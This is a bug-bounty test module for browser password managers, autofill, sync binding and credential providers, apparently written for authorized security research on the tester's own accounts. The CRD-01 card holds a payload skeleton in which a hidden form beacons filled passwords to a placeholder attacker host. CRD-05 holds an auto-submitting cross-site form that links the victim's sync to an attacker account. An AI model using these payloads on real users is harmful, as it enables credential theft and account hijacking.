---
description: >-
  12 test cards for autofill origin matching, sync binding, credential
  providers, association files, export/import and shared account stores.
---

# CRD · Sync, Passwords, Autofill and Credential Providers

A browser holds the user's most reusable secrets: saved passwords, cards, addresses, passkeys, a synced profile. This module tests **where those secrets are released, to whom, and how sync/account binding is triggered**.

**Root cause pattern:** the fill decision is keyed to the wrong origin or frame (displayed vs real, sub-frame vs top, scheme/port/public-suffix mismatch); or an account-binding action (enable sync, link account, import credentials) happens without user intent.

**Attacker models:** `W` · `F` (cross-origin frames) · `L` · `A`. **Typical programs that pay:** browser programs — **sync, password manager and autofill sit in the highest vendor tiers** — and app programs when a super-app has its own credential store.

{% hint style="info" %}
**Start here.** CRD-02 (origin matching rules — the quiet source of most real bugs), CRD-05 (can a page or link bind the profile to an attacker's sync account?), CRD-07 (association-file integrity for credential sharing, **per TLD variant**). For every case use **marker credentials on your own test accounts only**.
{% endhint %}

| ID     | Case                                                                | Attacker | Gesture | Oracle            | Typical program fit |
| ------ | ------------------------------------------------------------------- | -------- | ------- | ----------------- | ------------------- |
| CRD-01 | Autofill into cross-origin or sandboxed frames and invisible fields | F, W     | G0–G1   | cross-origin read | browser             |
| CRD-02 | Origin matching: scheme, port, subdomain, public suffix, userinfo   | W        | G0–G1   | cross-origin read | browser             |
| CRD-03 | Autofill into app-hosted WebViews and native fields                 | W        | G1      | cross-origin read | browser / app       |
| CRD-04 | Save/update prompt spoof; silent overwrite                          | W        | G1      | native result     | browser             |
| CRD-05 | Sync enable/disable/account link from a page or deeplink            | W, L     | G0–G1   | native result     | browser (high)      |
| CRD-06 | Recovery key, master password and biometric gates at the app layer  | A, P     | G0–G2   | native result     | browser / app       |
| CRD-07 | Association-file integrity for credential sharing                   | N        | G0      | header log        | browser / app       |
| CRD-08 | Credential-provider extension and passkey flows                     | A, W     | G1      | native result     | browser / app       |
| CRD-09 | Card/address autofill: security code, frames, gesture               | F, W     | G1      | cross-origin read | browser             |
| CRD-10 | Export/import, clipboard lifetime, plaintext in shared containers   | A, P     | G0–G2   | native result     | browser / app       |
| CRD-11 | Extension-based managers: DOM clickjacking of the fill UI           | W        | G1      | cross-origin read | browser             |
| CRD-12 | Shared account store across vendor apps                             | A, L     | G0–G1   | native result     | app                 |

<details>

<summary><strong>CRD-01 — Autofill into cross-origin or sandboxed frames and invisible fields</strong></summary>

**Why it works:** the manager fills when it finds a login form it considers "the page's"; a hidden or off-screen form, or a form inside a cross-origin iframe, is filled with the _top_ page's credentials without the user seeing it.

**Attacker / gesture:** `F`, `W` · `G0` (auto) or `G1` (tap anywhere to trigger the fill UI) · **Class:** CWE-200 / CWE-1021

**Steps**

1. Save a marker credential for `https://<victim-origin>` on your test profile.
2. Page 1 (the victim origin you control): embed `<iframe src="https://<attacker-host>/f">` containing `<form>` with `username`/`password` fields (visible, then `opacity:0`, `1px`, off-screen, `display:none`).
3. Visit the page; trigger fill (autofill on load, or one tap); read the form values from inside the iframe and beacon them.
4. Repeat for the converse: attacker top page framing the victim login.

**Payload skeleton**

```html
<form id=f><input name=u autocomplete=username style="opacity:0;position:absolute"><input name=p type=password autocomplete=current-password style="opacity:0;position:absolute"></form>
<script>setInterval(()=>{ if (f.p.value) navigator.sendBeacon('https://<attacker-host>/log?case=CRD-01',JSON.stringify({u:f.u.value,p:f.p.value})); },500)</script>
```

**Oracle:** cross-origin read — the marker password arrives at the listener.

**Controls:** the same fields on an unrelated origin are not filled.

**Differential baseline:** upstream browsers require a user gesture/selection and never fill cross-origin frames.

**Kill rules:** fill needs the user to explicitly pick the credential _for that frame's origin_; biometric/OS gate every time.

**Impact:** credential theft with one visit — browser-program high tier.

**Chains to:** CRD-02, SPF-01 · **Prior art:** "AutoSpill" (Gangwal et al., CODASPY 2023 / Black Hat Europe 2023: Android autofill into a WebView leaks credentials to the host app).

</details>

<details>

<summary><strong>CRD-02 — Origin matching for saved credentials: scheme, port, subdomain, public-suffix handling, userinfo</strong></summary>

**Why it works:** the store matches by "host string" or "registrable domain" with custom rules; mismatches on scheme (`http` vs `https`), port, sibling subdomains, public-suffix list age, or userinfo release a credential to a site that should not get it.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-346

**Steps**

1. Save a credential for `https://<victim-origin>/login`.
2. Visit lookalike origins you control and see which are offered/filled: `http://<victim-origin>` (downgrade), `https://<victim-origin>:8443`, `https://x.<victim-origin>`, `https://<victim-origin>.<attacker-host>`, `https://<victim-origin>@<attacker-host>/`, a host under a _recent_ public-suffix change, `file:` / `blob:` / `data:` documents that _inherit_ the origin.
3. Record: offered / auto-filled / filled after tap.

**Oracle:** cross-origin read per vector.

**Controls:** the exact origin is filled; an unrelated origin never.

**Kill rules:** http-to-https mismatch needs a network attacker (`N`) — say so; many programs accept `N` here (HSTS context), some do not.

**Impact:** silent credential release to an attacker-controlled page.

**Chains to:** SPF-01…SPF-05, CRD-01 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-03 — Autofill into app-hosted WebViews and the host app's native fields</strong></summary>

**Why it works:** OS-level autofill (credential provider) and WebView autofill pair a _package_ with credentials by domain association; a malicious app embedding a WebView — or a WebView in the vendor app loading attacker content — may receive the user's credentials meant for the real site.

**Attacker / gesture:** `A`, `W` · `G1` · **Class:** CWE-522

**Steps**

1. iOS: credential-provider extension + app/domain association (CRD-07); Android: autofill framework with `assetlinks`/digital asset links verification and WebView hints.
2. In a **test app of yours**, embed a WebView loading a page that claims `<victim-origin>` identity (or load the real one in a `WKWebView`) and trigger autofill.
3. In the vendor app: load attacker content in its in-app view (EXT-02) and trigger autofill.

**Oracle:** cross-origin read — credential value observed by the test app/page.

**Controls:** the OS refuses to fill into an app without the verified association.

**Kill rules:** requires the user to unlock the manager and explicitly choose the entry _for a clearly displayed host_.

**Chains to:** EXT-02, CRD-02 · **Prior art:** "AutoSpill" (Gangwal et al., 2023).

</details>

<details>

<summary><strong>CRD-04 — Save or update prompt spoof; silent overwrite of an existing credential</strong></summary>

**Why it works:** "Save password?" and "Update password?" are driven by form submissions the page controls; they can show the wrong origin, appear after a redirect, or update a saved credential for a _different_ site with a page-chosen value.

**Attacker / gesture:** `W` · `G1` · **Class:** CWE-451 / CWE-345

**Steps**

1. Submit a form with `type=password` fields from `<attacker-host>` whose `action`/`formaction` or navigation target shows a trusted host (SPF-01/02 pending-navigation states).
2. Check which origin the save/update prompt names; try updating an existing entry by posting a changed password for the same username on a matched origin (CRD-02 vectors).
3. Silent overwrite: does a form in a hidden frame update the stored password without a prompt?

**Oracle:** native result — saved credential changed; UI-vs-origin pair for the prompt.

**Controls:** the prompt names the real origin and requires the user's confirmation.

**Kill rules:** prompt always shows the committed origin and needs a tap.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-05 — Sync enable, disable or account link triggered by a page or deeplink (sync to an attacker account)</strong></summary>

**Why it works:** enabling sync/linking an account is exposed as a web-reachable endpoint or a bridge/deeplink action. If it relies on cookies and lacks CSRF protection or user confirmation, a page can bind the victim's browser profile to the **attacker's** sync account (or turn sync off), exposing future data or pulling attacker data in.

**Attacker / gesture:** `W`, `L` · `G0–G1` · **Class:** CWE-352 / CWE-284

**Steps**

1. Observe the app's sync enable flow (proxy/hook on your lab device): endpoints, parameters, CSRF tokens, `Origin`/`Referer` checks, bridge methods (`enableSync`-like names from BRG-01).
2. Replay from `<attacker-host>` as a cross-site request (form POST/GET/fetch with cookies) against your own victim profile.
3. Try deeplinks and bridge calls (BRG-02/12) for the same action; check what confirmation UI appears and what it names.

**Payload skeleton**

```html
<form action="https://<sync-host>/<enable-path>" method="POST"><input name="<account-param>" value="<attacker-account>"></form><script>document.forms[0].submit()</script>
```

**Oracle:** native result — profile bound to the attacker's account (your own two accounts); later items appear on the attacker side.

**Controls:** a normal enable requires an in-app confirmation.

**Kill rules:** CSRF token or SameSite + explicit confirmation required.

**Impact:** profile data to attacker account — **sync tier** in browser programs.

**Chains to:** BRG-12, AUTH-06 · **Prior art:** CVE-2016-8504 (sync-form CSRF stole profile data in a desktop browser).

</details>

<details>

<summary><strong>CRD-06 — Recovery key, master password and biometric gates at the app layer</strong></summary>

**Why it works:** vendor-level locks (biometric gate for the manager, master password, recovery key) are enforced in app code — UI-only locks, replayable `LAContext`/`BiometricPrompt` results, or recovery-key endpoints reachable without the gate.

**Attacker / gesture:** `A`, `P` · `G0–G2` · **Class:** CWE-287 / CWE-306

**Steps**

1. Map the gate: where is the check (UI screen vs data-access layer)? What does the key/recovery API require (auth, device binding)?
2. Lab-only: bypass the UI check with instrumentation (hook the biometric reply) and test whether the _protected action_ completes (reveal a password, export, change recovery key). A bypass that stops at "UI opens" is not a finding.
3. Check server-side recovery endpoints: can a bridge/web call write or rotate the recovery key (`…:write` scopes)?

**Oracle:** native result — secret revealed/exported without the gate (on your own data).

**Controls:** the gate works when not bypassed.

**Kill rules:** requires jailbreak/root + instrumentation and no remote path; programs exclude jailbreak-dependent items.

**Chains to:** AUTH-11, BRG-13 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-07 — Association-file integrity for credential sharing, per TLD variant</strong></summary>

**Why it works:** credential sharing between a domain and an app relies on an association file (`apple-app-site-association` with `webcredentials`, Android digital asset links). A _forgotten ccTLD variant_, a dangling subdomain, or a stale app ID lets someone else host a valid file and receive credentials.

**Attacker / gesture:** `N`, `A` · `G0` · **Class:** CWE-346 / CWE-1390

**Steps**

1. From entitlements/manifest list every associated domain (`webcredentials:`, `applinks:`, asset links).
2. For each domain **and each TLD variant** the vendor operates: request `https://<domain>/.well-known/apple-app-site-association` and the Android asset-links file (HEAD, then GET, without following redirects); check status, content-type, and that listed app/team IDs belong to the vendor.
3. DNS: is every associated host resolvable and owned (no dangling CNAME/NS)? WHOIS for non-vendor domains in the list.

**Oracle:** header log — a domain returning no file/a third party's file/an unregistered or unowned name.

**Controls:** the primary domain returns a valid vendor-only file.

**Kill rules:** domains outside the program's scope; the missing variant is not in the entitlement list.

**Impact:** credential autofill/universal-link capture for a domain you control.

**Chains to:** EXT-09, CRD-03 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-08 — Credential-provider extension and passkey flows: relying-party check, requesting-app identity</strong></summary>

**Why it works:** provider extensions and passkey APIs must verify the _relying party_ and, on mobile, the _requesting app identity_; shortcuts skip one of them.

**Attacker / gesture:** `A`, `W` · `G1` · **Class:** CWE-345 / CWE-1021

**Steps**

1. Static: the extension's entitlements, shared containers (LOC-04), UI classes (`ASCredentialProviderViewController`, Android `CredentialProviderService`).
2. Dynamic: request credentials for `rpId=<victim-origin>` from a test app/page that does not control that domain; observe whether the provider offers them and what it displays.
3. Passkey: attempt creation/assertion with a mismatched `rpId`/origin; check clientDataJSON origin binding on the server side (own RP).

**Oracle:** native result — credential/assertion produced for a non-matching RP.

**Controls:** the correct RP works; mismatch is refused.

**Kill rules:** OS enforces RP/app association before the provider is invoked.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-09 — Card and address autofill: security-code handling, cross-origin frames, gesture requirement</strong></summary>

**Why it works:** cards autofill into forms across frames; the card number can be filled without the security code gate (or with it stored), and invisible fields collect addresses/phones.

**Attacker / gesture:** `F`, `W` · `G1` · **Class:** CWE-200

**Steps**

1. Test marker cards/addresses (test numbers only). Visible vs hidden form fields (`autocomplete=cc-number`, `cc-csc`, `address-line1`, `tel`), top-level vs cross-origin iframe, with/without gesture.
2. Check whether the fill requires re-authentication (biometric/OS) and whether the filled values are readable to the frame that hosts the field.

**Oracle:** cross-origin read of marker card/address values.

**Controls:** upstream browsers prompt per use and fill only the focused field.

**Kill rules:** every fill is an explicit user action naming the receiving origin.

**Chains to:** CRD-01 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-10 — Export and import, clipboard lifetime, plaintext in shared containers</strong></summary>

**Why it works:** password export CSVs, copied passwords, backups and app-group containers extend the secret's lifetime beyond the vault.

**Attacker / gesture:** `A`, `P` · `G0–G2` · **Class:** CWE-312 / CWE-316

**Steps**

1. Export a vault (what protects the file? a re-auth step? stored in a world-readable location?); import a hostile CSV/JSON (formula injection is excluded by many programs; look for parser crashes only if in scope).
2. Clipboard: how long does a copied password stay? is it marked sensitive/local-only (iOS `UIPasteboard` expiration/local-only, Android `EXTRA_IS_SENSITIVE`)?
3. App-group/shared containers: plaintext tokens or password caches (LOC-02).

**Oracle:** native result — secret retrievable without the vault gate (on your own data).

**Controls:** documented behaviour.

**Kill rules:** needs physical access, jailbreak/root, or the unlocked device → usually excluded.

**Chains to:** LOC-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-11 — Extension-based managers: DOM-based clickjacking of the fill UI</strong></summary>

**Why it works:** manager extensions inject their fill UI **into the page DOM**; a page that can style or move that DOM (opacity, overlay, `pointer-events`) can make the user click "fill" invisibly and then read the filled values.

**Attacker / gesture:** `W` · `G1` (one decoy click) · **Class:** CWE-1021

**Steps**

1. On desktop (or mobile with a content-script manager): find the injected element (shadow DOM or iframe?) and its predictable selectors.
2. Page with a decoy button positioned over the fill control; set the injected element `opacity: 0.01`/`pointer-events` through selectors where possible.
3. Detect fill with the Section CRD-01 form and beacon the values.

**Oracle:** cross-origin read after a single decoy click.

**Controls:** a closed shadow root + browser-chrome UI resists this.

**Kill rules:** the manager UI is in browser chrome (not the page DOM), or requires an unforgeable gesture.

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>CRD-12 — Shared account store across vendor apps: import or export reachable by links or other apps</strong></summary>

**Why it works:** the vendor's apps pool accounts (shared keychain group, account-manager service, "share accounts" links). A link or intent that triggers import/export is a new entry point to credentials.

**Attacker / gesture:** `A`, `L` · `G0–G1` · **Class:** CWE-522

**Steps**

1. Find pooling mechanisms: keychain access groups, app groups, exported account services/providers, universal-link paths named like `share`/`import`/`export`/`transfer`.
2. Open those links with your own test data; observe whether an account is imported silently, with what confirmation and which identity is shown.
3. From a co-installed non-vendor app: try to read the shared store (provider URIs, pasteboard types, custom URL schemes).

**Oracle:** native result — account/credential appears in the target app, or readable by the other app (own accounts).

**Controls:** vendor-signed app reads; others cannot.

**Kill rules:** same-team signing or root/jailbreak required.

**Chains to:** AUTH-10, LOC-02 · **Prior art:** no public reference collected.

</details>

## Sweeps and chains

* **Sibling sweep:** every credential type (password, card, address, passkey, token) × every context (top, cross-origin frame, popup, WebView, extension UI).
* **Chains:** SPF-01/02 → CRD-02 (spoofed host + host-keyed fill) · CRD-05 + CSRF-prone endpoint → persistent exfiltration · CRD-07 + EXT-09 (dangling link domain).
* **Regression lane:** re-fetch association files for every TLD variant each release; diff the list of domains in entitlements.

## Kill rules for this module

* [ ] Fill happens only after the user taps a credential _and_ the prompt names the correct origin → expected behaviour.
* [ ] Requires jailbreak/root, an unlocked/unattended device, or a modified app → kill.
* [ ] Needs a changed default (autofill turned on from off) → kill for browser programs.
* [ ] Only theoretical (no marker credential actually reached the listener) → not finished.
* [ ] "IDN lookalike" without a real fill-decision bug → excluded class; test CRD-02 for the _fill logic_, not the display.

## References

CVE-2016-8504 · "AutoSpill" (Gangwal, Singh, Srivastava — CODASPY 2023, Black Hat Europe 2023).
